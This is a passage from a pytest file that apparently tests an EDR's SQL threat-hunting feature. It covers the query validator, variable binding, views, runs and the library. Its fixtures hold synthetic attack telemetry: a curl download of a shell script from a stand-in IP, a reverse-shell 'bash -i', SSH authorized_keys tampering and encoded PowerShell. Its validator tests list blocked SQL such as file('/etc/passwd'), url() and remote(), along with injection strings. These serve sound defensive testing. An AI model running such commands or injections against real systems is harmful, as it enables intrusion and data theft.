"""Hunting with SQL on the data lake (openedr/hunt.py, docs/features/hunting-sql.md): validator, variables, views,
asynchronous runs, library, saved queries; the tenant isolation and RBAC checks are in tests/test_hunt_security.py.

These tests run the hunts with the owner's connection (``hunt_owner_fallback``, test-only): the per-tenant hunters of
production are exercised in tests/test_hunt_security.py."""

import time
import uuid
from datetime import UTC, datetime, timedelta

import pytest

from openedr import clickhouse, device_dim, hunt
from openedr.http import ApiError
from openedr.settings import get_settings
from tests.conftest import auth, enroll, login, make_enrollment_token, make_tenant, make_user

NOW = datetime.now(UTC).replace(microsecond=0)
SHA = "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"


@pytest.fixture(autouse=True)
def _owner_fallback(monkeypatch):
    monkeypatch.setattr(get_settings(), "hunt_owner_fallback", True)
    monkeypatch.setattr(hunt, "RUNS_PER_MINUTE", 10_000)  # the suite runs faster than any analyst (rate limit test)


# ----------------------------------------------------------------------------- synthetic data


def event(tenant: str, device: str, feed: str, cols: dict[str, str], ago_s: int) -> list:
    t = NOW - timedelta(seconds=ago_s)
    return [tenant, device, feed, uuid.uuid4().hex * 2, t, int(t.timestamp()), "", NOW, 1, 0, cols]


def seed(tenant: str, marker: str = "a") -> dict[str, str]:
    """One Linux and one Windows device of ``tenant`` with a small, connected story in every feed."""
    linux, windows = str(uuid.uuid4()), str(uuid.uuid4())
    boot = uuid.uuid4().hex[:8]
    guid = {pid: f"{boot}:{pid}:{pid * 10}" for pid in (1, 100, 200, 300)}
    rows = [
        event(
            tenant,
            linux,
            "process_events",
            {
                "pid": "1",
                "parent": "0",
                "path": "/usr/lib/systemd/systemd",
                "cmdline": "/sbin/init",
                "process_guid": guid[1],
                "mode": "snapshot",
                "username": "root",
            },
            3000,
        ),
        event(
            tenant,
            linux,
            "process_events",
            {
                "pid": "100",
                "parent": "1",
                "path": "/usr/bin/bash",
                "cmdline": "bash -i",
                "process_guid": guid[100],
                "parent_guid": guid[1],
                "username": "deploy",
                "uid": "1000",
            },
            600,
        ),
        event(
            tenant,
            linux,
            "process_events",
            {
                "pid": "200",
                "parent": "100",
                "path": "/usr/bin/curl",
                "cmdline": f"curl -s http://198.51.100.7/{marker}.sh",
                "process_guid": guid[200],
                "parent_guid": guid[100],
                "username": "deploy",
                "uid": "1000",
                "sha256": SHA,
            },
            500,
        ),
        event(
            tenant,
            linux,
            "process_events",
            {
                "pid": "300",
                "parent": "100",
                "path": f"/tmp/evil-{marker}",
                "cmdline": f"/tmp/evil-{marker} --persist",
                "process_guid": guid[300],
                "parent_guid": guid[100],
                "username": "deploy",
                "uid": "1000",
            },
            400,
        ),
        event(
            tenant,
            linux,
            "file_events",
            {
                "pid": "300",
                "executable": f"evil-{marker}",
                "action": "modified",
                "target_path": "/root/.ssh/authorized_keys",
                "uid": "0",
            },
            390,
        ),
        event(
            tenant,
            linux,
            "network_connections",
            {
                "pid": "200",
                "executable": "curl",
                "direction": "outbound",
                "protocol": "tcp",
                "remote_address": "198.51.100.7",
                "remote_port": "443",
                "local_port": "50000",
                "sni": "evil.example",
                "count": "1",
                "bytes_sent": "300",
                "bytes_received": "5000",
            },
            450,
        ),
        event(
            tenant,
            linux,
            "dns_events",
            {
                "pid": "200",
                "executable": "curl",
                "query": f"{marker}.evil.example",
                "query_type": "A",
                "resolver": "127.0.0.53",
                "count": "1",
            },
            460,
        ),
        event(
            tenant,
            linux,
            "user_events",
            {
                "type": "1112",
                "pid": "811",
                "address": "203.0.113.9",
                "terminal": "pts/0",
                "message": "login user=deploy tty=pts/0 host=203.0.113.9 pid=811",
            },
            700,
        ),
        event(
            tenant,
            linux,
            "detections",
            {
                "alert_id": "al-1",
                "severity": "high",
                "name": "Reverse shell",
                "rule_id": "linux.reverse_shell",
                "mitre": "T1059.004",
                "pid": "100",
                "ppid": "1",
                "exe": "/usr/bin/bash",
                "cmdline": "bash -i",
                "parent_exe": "/usr/lib/systemd/systemd",
                "process_guid": guid[100],
                "parent_guid": guid[1],
                "user": "deploy",
            },
            590,
        ),
        event(
            tenant,
            linux,
            "av_events",
            {
                "kind": "clean",
                "threat_name": "EICAR-Test-File",
                "path": f"/tmp/evil-{marker}",
                "sha256": SHA,
                "succeeded": "true",
                "result": "quarantined",
            },
            380,
        ),
        event(
            tenant,
            windows,
            "process_events",
            {
                "pid": "4000",
                "parent": "700",
                "action": "start",
                "path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "cmdline": "powershell.exe -enc SQBFAFgA",
                "process_guid": "win:4000:1",
                "parent_guid": "win:700:1",
                "user": "CORP\\bob",
                "integrity": "high",
            },
            300,
        ),
        event(
            tenant,
            windows,
            "process_events",
            {
                "pid": "700",
                "parent": "4",
                "action": "start",
                "path": "C:\\Windows\\explorer.exe",
                "cmdline": "explorer.exe",
                "process_guid": "win:700:1",
                "user": "CORP\\bob",
            },
            3500,
        ),
        event(tenant, linux, "syslog_events", {"message": f"marker {marker}"}, 100),
        event(
            tenant,
            windows,
            "fim_events",
            {
                "change": "modified",
                "target_kind": "registry_value",
                "path": "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
                "value_name": "Updater",
                "value_type": "REG_SZ",
                "user": "CORP\\bob",
                "process": "reg.exe",
            },
            200,
        ),
    ]
    clickhouse.client().insert("events", rows, column_names=clickhouse.EVENT_COLUMNS)
    clickhouse.client().insert(
        "device_dim",
        [
            [tenant, linux, f"web-{marker}", "linux", "Ubuntu 24.04", NOW],
            [tenant, windows, f"win-{marker}", "windows", "Windows 11", NOW],
        ],
        column_names=device_dim.COLUMNS,
    )
    return {"linux": linux, "windows": windows, "guid_bash": guid[100], "guid_curl": guid[200]}


@pytest.fixture(scope="module")
def world():
    ta, tb = make_tenant(), make_tenant()
    data_a, data_b = seed(str(ta), "a"), seed(str(tb), "b")
    _, analyst = make_user(ta, "analyst")
    _, analyst2 = make_user(ta, "analyst")
    _, admin = make_user(ta, "admin")
    _, viewer = make_user(ta, "viewer")
    _, analyst_b = make_user(tb, "analyst")
    return {
        "ta": ta,
        "tb": tb,
        "a": data_a,
        "b": data_b,
        "analyst": analyst,
        "analyst2": analyst2,
        "admin": admin,
        "viewer": viewer,
        "analyst_b": analyst_b,
    }


def wait(api, token: str, run_id: str, timeout: float = 30) -> dict:
    deadline = time.monotonic() + timeout
    while True:
        r = api.get(f"/api/hunt/runs/{run_id}", headers=auth(token))
        assert r.status_code == 200, r.text
        body = r.json()
        if body["status"] != "running" or time.monotonic() > deadline:
            return body
        time.sleep(0.05)


def run(api, token: str, sql: str, **extra) -> dict:
    r = api.post("/api/hunt/runs", json={"sql": sql, **extra}, headers=auth(token))
    assert r.status_code == 202, r.text
    assert r.json()["status"] == "running"
    return wait(api, token, r.json()["id"])


def as_dicts(body: dict) -> list[dict]:
    names = [c["name"] for c in body["columns"]]
    return [dict(zip(names, row, strict=True)) for row in body["rows"]]


# ----------------------------------------------------------------------------- validator


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT * FROM process",
        "select process_name from process -- SETTINGS in a comment\n",
        "SELECT 'SETTINGS FORMAT system.query_log' AS x FROM process",
        "/* DROP TABLE x */ SELECT 1 FROM process;",
        "WITH p AS (SELECT * FROM process) SELECT count() FROM p",
        "WITH a AS (SELECT device_id FROM process), b AS (SELECT device_id FROM network) "
        "SELECT * FROM a JOIN b USING device_id",
        "SELECT p.process_name, n.dst_ip FROM process AS p LEFT JOIN network n ON n.process_guid = p.process_guid",
        "SELECT extract(process_path, '[^/]+$'), toYear(time) FROM process WHERE process_name IN ('a', 'b')",
        "SELECT EXTRACT(DAY FROM time) FROM process",
        "SELECT trim(BOTH ' ' FROM process_name), position('a' IN process_name) FROM process",
        "SELECT number FROM numbers(10) CROSS JOIN process",
        "SELECT * FROM process WHERE device_id IN (SELECT device_id FROM detection)",
        "SELECT x FROM process ARRAY JOIN [1, 2] AS x",
        "SELECT format('{}-{}', process_name, user_name) FROM process",
        "SELECT * FROM process, network",
        'SELECT "process_name" FROM "process"',
    ],
)
def test_validator_accepts(sql):
    a = hunt.analyze(sql)
    assert a.views or a.ctes


@pytest.mark.parametrize(
    ("sql", "fragment"),
    [
        ("SELECT * FROM process SETTINGS max_execution_time = 3600", "SETTINGS"),
        ("SELECT * FROM process FORMAT JSON", "FORMAT"),
        ("SELECT * FROM process INTO OUTFILE '/tmp/x'", "INTO"),
        ("SELECT * FROM process; SELECT * FROM file", "uma instrução"),
        ("SELECT * FROM process; DROP TABLE events", "uma instrução"),
        ("DROP TABLE events", "SELECT ou WITH"),
        ("INSERT INTO events SELECT * FROM process", "SELECT ou WITH"),
        ("SHOW TABLES", "SELECT ou WITH"),
        ("EXPLAIN SELECT 1", "SELECT ou WITH"),
        ("SELECT * FROM system.query_log", "não"),
        ("SELECT * FROM process WHERE 1 IN (SELECT 1 FROM system.processes)", "não"),
        ('SELECT * FROM "system"."query_log"', "não"),
        ("SELECT * FROM `system`.processes", "não"),
        ("SELECT * FROM information_schema.tables", "information_schema"),
        ("SELECT * FROM INFORMATION_SCHEMA.TABLES", "information_schema"),
        ("SELECT * FROM url('http://127.0.0.1:8123/', 'LineAsString')", "url"),
        ("SELECT * FROM process WHERE 1 IN (SELECT * FROM remote('127.0.0.1', default.x))", "remote"),
        ("SELECT * FROM `remoteSecure`('h', 'db', 't')", "remoteSecure"),
        ("SELECT file('/etc/passwd') FROM process", "file"),
        ("SELECT * FROM s3('https://x/y')", "s3"),
        ("SELECT * FROM process JOIN mysql('h', 'd', 't', 'u', 'p') ON 1", "mysql"),
        ("SELECT * FROM executable('x', 'TSV', 'a String')", "executable"),
        ("SELECT * FROM numbers(10000000)", "limitada"),
        ("SELECT * FROM zeros(2000000)", "limitada"),
        ("SELECT * FROM numbers(rand())", "inteiros"),
        ("SELECT * FROM generateRandom('a String')", "generateRandom"),
        ("SELECT * FROM merge('openedr', '.*')", "merge"),
        ("SELECT * FROM view(SELECT 1)", "view"),
        ("SELECT dictGet('d', 'a', 1) FROM process", "dictGet"),
        ("SELECT joinGet('j', 'a', 1) FROM process", "joinGet"),
        ("SELECT * FROM ev_process", "não é uma view"),
        ("SELECT * FROM events_raw", "não é uma view"),
        ("SELECT * FROM openedr_test.events", "não é acessível"),
        ("SELECT * FROM other_db.events", "qualificados"),
        ("SELECT * FROM process WHERE device_id IN ev_process", "não é uma view"),
        ("SELECT * FROM _proc_image", "interno"),
        ("SELECT * FROM process WHERE x = {p:String}", "chaves"),
        ("SELECT $tag$x$tag$ FROM process", "heredoc"),
        ("SELECT 1 FROM process # comment", "não permitido"),
        ("SELECT 1", "view de hunting"),
        ("SELECT * FROM PROCESS", "quis dizer process"),
        ("SELECT * FROM process WHERE (1 = 1", "sem fechamento"),
        ("SELECT * FROM process WHERE 'x", "sem fechamento"),
        ("SELECT * FROM process /* open", "sem fechamento"),
        ("SELECT * FROM process; SET readonly = 0", "uma instrução"),
        ("SELECT * FROM process WHERE x = 1 KILL", "KILL"),
        ("SELECT * FROM process OPTIMIZE", "OPTIMIZE"),
        ("SELECT * FROM process WHERE `$$X$$` = 1", "identificador"),
        ("SELECT sleepEachRow(1) FROM process", "sleepEachRow"),
        # Audit I2: server fingerprinting.
        ("SELECT version() FROM process", "version"),
        ("SELECT hostName() FROM process", "hostName"),
        ("SELECT currentDatabase() FROM process", "currentDatabase"),
        ("SELECT user() FROM process", "user"),
        ("SELECT hasColumnInTable('openedr', 'events', 'x') FROM process", "hasColumnInTable"),
        # Audit A1: escapes, Unicode spaces and unchecked table positions.
        ("SELECT * FROM `\\x6fpenedr`.events", "sem '\\'"),
        ('SELECT * FROM "\\x73ystem".query_log', "sem '\\'"),
        ("SELECT * FROM process WHERE 1 IN openedr .events", "U+00A0"),
        ("SELECT * FROM numbers (10000000000)", "U+2002"),
        ("SELECT url　('x') FROM process", "U+3000"),
        ("SELECT﻿1 FROM process", "U+FEFF"),
        ("SELECT * FROM `prócess`", "ASCII"),
        ("SELECT * FROM process AS p JOIN dns AS d ON p.device_id = d.device_id, ev_process AS e", "não é uma view"),
        ("SELECT * FROM process AS p JOIN dns AS d USING (device_id), ev_process", "não é uma view"),
        ("SELECT * FROM process FINAL, ev_process", "não é uma view"),
        ("SELECT * FROM process p FINAL, events_raw", "não é uma view"),
        ("SELECT * FROM process AS array JOIN ev_process AS x ON 1 = 1", "não é uma view"),
        ("SELECT * FROM process AS p JOIN dns AS d ON p.x = d.x, system.query_log AS q", "não é acessível"),
        ("SELECT * FROM process WHERE x = openedr_test.events.x", "não é acessível"),
        ("SELECT * FROM process WHERE x = foo.bar", "não é uma view, CTE ou apelido"),
        ("WITH `_proc_image` AS (SELECT 1) SELECT * FROM `_proc_image`", "interno"),
    ],
)
def test_validator_refuses(sql, fragment):
    with pytest.raises(ApiError) as err:
        hunt.analyze(sql)
    assert err.value.status == 422
    assert fragment.lower() in err.value.message.lower(), err.value.message
    assert {"line", "column"} <= set(err.value.detail)


def test_validator_points_at_line_and_column():
    with pytest.raises(ApiError) as err:
        hunt.analyze("SELECT process_name\nFROM process\nWHERE 1 = 1\n  SETTINGS max_threads = 1")
    assert err.value.detail == {"line": 4, "column": 3, "token": "SETTINGS"}


def test_sql_size_limit():
    with pytest.raises(ApiError) as err:
        hunt.analyze("SELECT 1 FROM process WHERE " + " OR ".join(["1 = 1"] * 7000))  # noqa: S608 - test input
    assert err.value.code == "sql_too_large"


# ----------------------------------------------------------------------------- variables and compilation


def test_variables_become_bound_parameters_even_inside_literals():
    a = hunt.analyze(
        "SELECT * FROM process WHERE device_name LIKE '%$$Device$$%' AND process_pid = $$Pid$$ "
        "AND has($$Names$$, process_name) AND process_command_line ILIKE $$Command Line$$"
    )
    assert a.variables == ["Device", "Pid", "Names", "Command Line"]
    defs = [
        hunt.VariableDef(name="Device", type="string"),
        hunt.VariableDef(name="Pid", type="int"),
        hunt.VariableDef(name="Names", type="list_string"),
        hunt.VariableDef(name="Command Line", type="string"),
    ]
    bindings, params, _ = hunt.bind(
        a, defs, {"Device": "x'; DROP", "Pid": "42", "Names": ["a", "b"], "Command Line": ""}
    )
    sql = hunt.compile_query(a, bindings, 10).sql
    assert "concat('%', {v_device:String}, '%')" in sql
    assert "{v_pid:Int64}" in sql and "{v_names:Array(String)}" in sql and "{v_command_line:String}" in sql
    assert "DROP" not in sql and sql.endswith("LIMIT 11")
    assert params == {"v_device": "x'; DROP", "v_pid": 42, "v_names": ["a", "b"], "v_command_line": "%"}


def test_empty_variable_outside_like_is_required():
    a = hunt.analyze("SELECT * FROM process WHERE process_name = $$Name$$")
    with pytest.raises(ApiError) as err:
        hunt.bind(a, [hunt.VariableDef(name="Name")], {"Name": ""})
    assert err.value.code == "variable_required"


@pytest.mark.parametrize(
    ("var_type", "value"),
    [("int", "1 OR 1=1"), ("float", "nan"), ("ip", "10.0.0.0/8"), ("sha256", "abc"), ("datetime", "ontem")],
)
def test_typed_variables_refuse_bad_values(var_type, value):
    a = hunt.analyze("SELECT * FROM process WHERE x = $$V$$")
    with pytest.raises(ApiError) as err:
        hunt.bind(a, [hunt.VariableDef(name="V", type=var_type)], {"V": value})
    assert err.value.code == "variable_invalid"


def test_undeclared_variable_is_refused_with_its_position():
    a = hunt.analyze("SELECT *\nFROM process WHERE x = $$Nope$$")
    with pytest.raises(ApiError) as err:
        hunt.bind(a, [], {})
    assert err.value.code == "variable_unknown" and err.value.detail["line"] == 2


def test_comments_are_dropped_and_literals_keep_their_boundaries():
    a = hunt.analyze("SELECT 'it''s', 'a\\'b' -- c\nFROM process /* x */")
    sql = hunt.compile_query(a, {}, None).sql
    assert "--" not in sql and "/*" not in sql
    assert "'it\\'s'" in sql and "'a\\'b'" in sql


# ----------------------------------------------------------------------------- views and runs


def test_schema_matches_the_views(api, world):
    token = login(api, world["analyst"])
    body = api.get("/api/hunt/schema", headers=auth(token)).json()
    assert body["dialect"] == "clickhouse" and body["limits"]["max_rows"] == 10000
    assert body["limits"]["max_window_days"] == 31 and body["limits"]["max_sql_bytes"] == 32768
    client, settings = clickhouse.hunt_client(str(world["ta"]))
    settings.update({"SQL_openedr_from": "2026-01-01T00:00:00Z", "SQL_openedr_to": "2026-01-02T00:00:00Z"})
    for view in body["views"]:
        described = client.query(f"DESCRIBE TABLE {view['name']}", settings=settings).result_rows
        actual = [(name, hunt._plain_type(t)) for name, t, *_ in described]
        assert actual == [(c["name"], c["type"]) for c in view["columns"]], view["name"]
        assert all(c["description"] for c in view["columns"])
    assert [v["name"] for v in body["views"]] == list(hunt.VIEWS)


def test_process_view_resolves_the_parent_and_the_device(api, world):
    token = login(api, world["analyst"])
    body = run(api, token, "SELECT * FROM process WHERE process_name = 'curl'")
    assert body["status"] == "done", body["error"]
    [row] = as_dicts(body)
    assert row["device_name"] == "web-a" and row["device_os"] == "linux" and row["action"] == "exec"
    assert row["process_path"] == "/usr/bin/curl" and row["user_name"] == "deploy" and row["process_sha256"] == SHA
    assert (row["parent_name"], row["parent_path"], row["parent_command_line"]) == ("bash", "/usr/bin/bash", "bash -i")
    assert row["parent_guid"] == world["a"]["guid_bash"]
    assert body["time_column"] == "time" and body["row_count"] == 1 and body["truncated"] is False
    assert body["progress"]["read_rows"] > 0


def test_file_network_dns_resolve_the_process_by_pid(api, world):
    token = login(api, world["analyst"])
    [f] = as_dicts(run(api, token, "SELECT * FROM file"))
    assert f["file_path"] == "/root/.ssh/authorized_keys" and f["process_exe_raw"] == "evil-a"
    assert f["process_path"] == "/tmp/evil-a" and f["process_command_line"] == "/tmp/evil-a --persist"
    assert (f["parent_name"], f["user_name"], f["device_name"]) == ("bash", "deploy", "web-a")
    [n] = as_dicts(run(api, token, "SELECT * FROM network"))
    assert (n["process_path"], n["dst_ip"], n["dst_port"], n["parent_path"]) == (
        "/usr/bin/curl",
        "198.51.100.7",
        443,
        "/usr/bin/bash",
    )
    assert n["process_guid"] == world["a"]["guid_curl"]
    [d] = as_dicts(run(api, token, "SELECT * FROM dns"))
    assert (d["query"], d["process_command_line"]) == ("a.evil.example", "curl -s http://198.51.100.7/a.sh")


def test_other_views(api, world):
    token = login(api, world["analyst"])
    [a] = as_dicts(run(api, token, "SELECT * FROM auth"))
    assert (a["user_name"], a["src_ip"], a["type"]) == ("deploy", "203.0.113.9", 1112)
    [d] = as_dicts(run(api, token, "SELECT * FROM detection"))
    assert d["mitre"] == ["T1059.004"] and d["parent_name"] == "systemd" and d["process_name"] == "bash"
    [v] = as_dicts(run(api, token, "SELECT * FROM av"))
    assert (v["file_sha256"], v["blocked"], v["action"]) == (SHA, 1, "quarantined")
    [e] = as_dicts(run(api, token, "SELECT feed, columns['message'] AS m FROM events WHERE feed = 'syslog_events'"))
    assert e == {"feed": "syslog_events", "m": "marker a"}
    w = as_dicts(run(api, token, "SELECT process_name, parent_name, user_name FROM process WHERE action = 'start'"))
    assert {"process_name": "powershell.exe", "parent_name": "explorer.exe", "user_name": "CORP\\bob"} in w


def test_window_bounds_what_the_views_read(api, world):
    token = login(api, world["analyst"])
    old = (NOW - timedelta(days=3)).isoformat()
    body = run(
        api, token, "SELECT count() AS n FROM process", **{"from": old, "to": (NOW - timedelta(days=2)).isoformat()}
    )
    assert body["rows"] == [[0]]
    r = api.post(
        "/api/hunt/runs",
        json={"sql": "SELECT 1 FROM process", "from": "2026-01-01T00:00:00Z", "to": "2026-02-05T00:00:00Z"},
        headers=auth(token),
    )
    assert r.status_code == 422 and r.json()["error"]["code"] == "invalid_window"
    r = api.post(
        "/api/hunt/runs",
        json={"sql": "SELECT 1 FROM process", "from": "2026-02-05T00:00:00Z", "to": "2026-01-01T00:00:00Z"},
        headers=auth(token),
    )
    assert r.status_code == 422


def test_limit_truncates_and_pages(api, world):
    token = login(api, world["analyst"])
    body = run(
        api, token, "SELECT number FROM numbers(50) AS n CROSS JOIN (SELECT 1 FROM process LIMIT 1) AS p", limit=20
    )
    assert body["status"] == "done" and body["row_count"] == 20 and body["truncated"] is True
    page = api.get(f"/api/hunt/runs/{body['id']}?offset=15&limit=10", headers=auth(token)).json()
    assert page["rows"] == [[15], [16], [17], [18], [19]] and page["time_column"] is None


def test_variables_in_a_run_are_values_not_sql(api, world):
    token = login(api, world["analyst"])
    sql = "SELECT process_name FROM process WHERE device_name LIKE '$$Device$$' AND process_name = $$Name$$"
    for injection in ("'; DROP TABLE events; --", "' OR 1=1 --", "curl' OR '1'='1"):
        body = run(
            api,
            token,
            sql,
            variables=[
                {"name": "Device", "type": "string", "value": ""},
                {"name": "Name", "type": "string", "value": injection},
            ],
        )
        assert body["status"] == "done", body["error"]
        assert body["rows"] == []
    body = run(
        api,
        token,
        sql,
        variables=[
            {"name": "Name", "type": "string", "value": "curl"},
            {"name": "Device", "type": "string", "value": "web-%"},
        ],
    )
    assert body["rows"] == [["curl"]] and body["variables"] == {"Device": "web-%", "Name": "curl"}
    r = api.post(
        "/api/hunt/runs", json={"sql": sql, "variables": [{"name": "Device", "value": "%"}]}, headers=auth(token)
    )
    assert r.status_code == 422 and r.json()["error"]["code"] == "variable_unknown"


def test_query_errors_come_back_with_their_position(api, world):
    token = login(api, world["analyst"])
    body = run(api, token, "SELECT\n  no_such_column FROM process")
    assert body["status"] == "error" and body["error"]["code"] == "sql_invalid"
    r = api.post(
        "/api/hunt/validate", json={"sql": "SELECT process_name process_path x\nFROM process"}, headers=auth(token)
    )
    assert r.status_code == 422, r.text
    err = r.json()["error"]
    assert err["code"] == "sql_invalid" and err["detail"] == {"line": 1, "column": 34} and "x" in err["message"]
    ok = api.post(
        "/api/hunt/validate",
        json={"sql": "SELECT * FROM process WHERE device_name LIKE '$$Device$$' -- x", "variables": []},
        headers=auth(token),
    )
    assert ok.status_code == 200 and ok.json() == {"ok": True, "variables_found": ["Device"], "views": ["process"]}


def test_progress_cancel_and_active_run_limit(api, world):
    token = login(api, world["analyst2"])
    slow = "SELECT count() FROM process, numbers(1000000) AS a, numbers(1000000) AS b"
    ids = []
    for _ in range(hunt.MAX_ACTIVE_RUNS_PER_USER):
        r = api.post("/api/hunt/runs", json={"sql": slow}, headers=auth(token))
        assert r.status_code == 202, r.text
        ids.append(r.json()["id"])
    r = api.post("/api/hunt/runs", json={"sql": slow}, headers=auth(token))
    assert r.status_code == 429 and r.json()["error"]["code"] == "too_many_runs"
    time.sleep(1.0)
    running = api.get(f"/api/hunt/runs/{ids[0]}", headers=auth(token)).json()
    assert running["status"] == "running" and running["progress"]["elapsed_ms"] >= 0
    for run_id in ids:
        r = api.delete(f"/api/hunt/runs/{run_id}", headers=auth(token))
        assert r.status_code == 200 and r.json()["status"] == "cancelled"
    deadline = time.monotonic() + 10
    while time.monotonic() < deadline:
        left = (
            clickhouse.client()
            .query(
                "SELECT count() FROM system.processes WHERE has({ids:Array(String)}, query_id)",
                parameters={"ids": [f"hunt-{i}" for i in ids]},
            )
            .result_rows[0][0]
        )
        if left == 0:
            break
        time.sleep(0.2)
    assert left == 0
    assert wait(api, token, ids[0])["status"] == "cancelled"
    assert api.post("/api/hunt/runs", json={"sql": "SELECT 1 FROM process"}, headers=auth(token)).status_code == 202


def test_runs_are_private_to_their_author_and_admins(api, world):
    token = login(api, world["analyst"])
    body = run(api, token, "SELECT 1 FROM process LIMIT 1")
    other = login(api, world["analyst2"])
    assert api.get(f"/api/hunt/runs/{body['id']}", headers=auth(other)).status_code == 404
    admin = login(api, world["admin"])
    assert api.get(f"/api/hunt/runs/{body['id']}", headers=auth(admin)).status_code == 200
    viewer = login(api, world["viewer"])
    assert api.post("/api/hunt/runs", json={"sql": "SELECT 1 FROM process"}, headers=auth(viewer)).status_code == 403


def test_run_is_audited(api, world):
    from sqlalchemy import select

    from openedr.db import session_scope
    from openedr.models import AuditEvent

    token = login(api, world["analyst"])
    body = run(api, token, "SELECT process_name FROM process WHERE process_name = 'curl'", name="Curl")
    with session_scope() as db:
        event_ = db.execute(
            select(AuditEvent).where(AuditEvent.action == "hunt.run", AuditEvent.target_id == body["id"])
        ).scalar_one()
        assert event_.detail["sql_sha256"] == body["sql_sha256"] and event_.detail["status"] == "done"
        assert event_.detail["rows"] == 1 and event_.detail["name"] == "Curl" and event_.detail["views"] == ["process"]
        assert event_.detail["from"] == body["from"] and "duration_ms" in event_.detail


def test_csv_export_neutralises_formulas(api, world):
    token = login(api, world["analyst"])
    body = run(api, token, "SELECT '=HYPERLINK(\"x\")' AS f, ['a', 'b'] AS l FROM process LIMIT 1")
    r = api.get(f"/api/hunt/runs/{body['id']}/export.csv", headers=auth(token))
    assert r.status_code == 200 and r.headers["X-OpenEDR-Rows"] == "1"
    import csv
    import io

    rows = list(csv.reader(io.StringIO(r.text)))
    assert rows == [["f", "l"], ['\'=HYPERLINK("x")', '["a", "b"]']]


def test_expired_rows_are_purged(api, world):
    from openedr.db import session_scope
    from openedr.models import HuntRun

    token = login(api, world["analyst"])
    body = run(api, token, "SELECT 1 FROM process LIMIT 1")
    with session_scope() as db:
        db.get(HuntRun, uuid.UUID(body["id"])).expires_at = NOW - timedelta(minutes=1)
    with session_scope() as db:
        assert hunt.purge(db) >= 1
    after = api.get(f"/api/hunt/runs/{body['id']}", headers=auth(token)).json()
    assert after["expired"] is True and after["rows"] == []


# ----------------------------------------------------------------------------- library


def test_every_system_query_runs_on_synthetic_data(api, world):
    token = login(api, world["analyst"])
    lib = api.get("/api/hunt/library?source=datalake", headers=auth(token)).json()
    system = [q for q in lib["queries"] if q["visibility"] == "system"]
    assert {q["ref"] for q in system} >= {
        "system:dl_process_generic_linux",
        "system:dl_process_generic_windows",
        "system:dl_process_events_linux",
        "system:dl_process_events_windows",
        "system:dl_ssh_authorized_keys_changes",
        "system:dl_rare_binaries",
        "system:dl_process_from_tmp",
        "system:dl_network_by_process",
        "system:dl_dns_rare_domains",
        "system:dl_remote_logins",
    }
    results = {}
    for q in system:
        values = [{"name": "SHA256", "type": "sha256", "value": SHA}] if q["ref"] == "system:dl_av_by_sha256" else []
        body = run(
            api,
            token,
            q["sql"],
            query_ref=q["ref"],
            variables=values,
            **{"from": (NOW - timedelta(days=1)).isoformat(), "to": (NOW + timedelta(minutes=1)).isoformat()},
        )
        assert body["status"] == "done", (q["ref"], body["error"])
        assert body["row_count"] > 0, q["ref"]
        results[q["ref"]] = as_dicts(body)
    generic = results["system:dl_process_generic_linux"]
    curl = next(r for r in generic if r["process_name"] == "curl")
    assert curl["Devices_With_Observable"] == 1 and curl["Device_List"] == ["web-a"] and curl["Counter"] == 1
    assert curl["PID_LIST"] == [world["a"]["guid_curl"]] and curl["Parent_PID_LIST"] == [world["a"]["guid_bash"]]
    assert curl["FirstSeen"] == curl["LastSeen"]
    [ssh] = results["system:dl_ssh_authorized_keys_changes"]
    assert ssh["process_path"] == "/tmp/evil-a" and ssh["parent_name"] == "bash"
    assert {r["process_path"] for r in results["system:dl_process_from_tmp"]} == {"/tmp/evil-a"}
    windows = results["system:dl_process_generic_windows"]
    assert {r["process_name"] for r in windows} == {"powershell.exe", "explorer.exe"}
    # Ignore when > N Duplicates: a group that repeats more than N times disappears.
    body = run(
        api,
        token,
        generic_sql(),
        query_ref="system:dl_process_generic_linux",
        variables=[{"name": "Ignore when > N Duplicates", "type": "int", "value": 0}],
    )
    assert body["rows"] == []


def generic_sql() -> str:
    return hunt.system_query("system:dl_process_generic_linux")["sql"]


def test_library_merges_live_and_saved_queries_with_counts(api, world):
    token = login(api, world["analyst"])
    lib = api.get("/api/hunt/library", headers=auth(token)).json()
    ids = [c["id"] for c in lib["categories"]]
    assert ids == [c["id"] for c in hunt.CATEGORIES] and "recent" in ids and "windows_registry" in ids
    sources = {q["source"] for q in lib["queries"]}
    assert sources == {"datalake", "live"}
    process = next(c for c in lib["categories"] if c["id"] == "process")
    assert process["count"]["datalake"] >= 5 and process["count"]["live"] >= 1 and process["icon"] == "processes"
    live = [q for q in lib["queries"] if q["source"] == "live"]
    assert all(q["category"] in hunt.CATEGORY_IDS for q in live)
    windows_only = api.get("/api/hunt/library?os=windows&source=live", headers=auth(token)).json()["queries"]
    assert windows_only and all("windows" in q["os"] for q in windows_only)
    found = api.get("/api/hunt/library?q=authorized_keys", headers=auth(token)).json()["queries"]
    assert any(q["ref"] == "system:dl_ssh_authorized_keys_changes" for q in found)
    run(api, token, generic_sql(), query_ref="system:dl_process_generic_linux")
    recent = api.get("/api/hunt/library?category=recent", headers=auth(token)).json()["queries"]
    assert recent[0]["ref"] == "system:dl_process_generic_linux" and recent[0]["last_run_at"]


def test_live_reference_points_to_live_discover(api, world):
    token = login(api, world["analyst"])
    live = next(q for q in api.get("/api/hunt/library?source=live", headers=auth(token)).json()["queries"])
    r = api.post("/api/hunt/runs", json={"sql": "SELECT 1 FROM process", "query_ref": live["ref"]}, headers=auth(token))
    assert r.status_code == 422 and r.json()["error"]["code"] == "live_query"


# ----------------------------------------------------------------------------- saved queries


def test_saved_queries_crud_visibility_and_rbac(api, world):
    analyst, other, admin = (login(api, world[k]) for k in ("analyst", "analyst2", "admin"))
    body = {
        "title": f"Curl suspeito {uuid.uuid4().hex[:6]}",
        "description": "curl para IP",
        "category": "process",
        "source": "datalake",
        "sql": "SELECT * FROM process WHERE process_name ILIKE '$$Name$$'",
        "variables": [{"name": "Name", "type": "string", "label": "Nome", "default": "curl"}],
        "default_range": "7d",
        "visibility": "private",
        "mitre": ["T1105"],
    }
    r = api.post("/api/hunt/queries", json=body, headers=auth(analyst))
    assert r.status_code == 201, r.text
    saved = r.json()
    assert saved["ref"] == f"saved:{saved['id']}" and saved["editable"] and saved["visibility"] == "private"
    assert api.get(f"/api/hunt/queries/{saved['id']}", headers=auth(other)).status_code == 404
    other_lib = api.get("/api/hunt/library?category=custom", headers=auth(other)).json()["queries"]
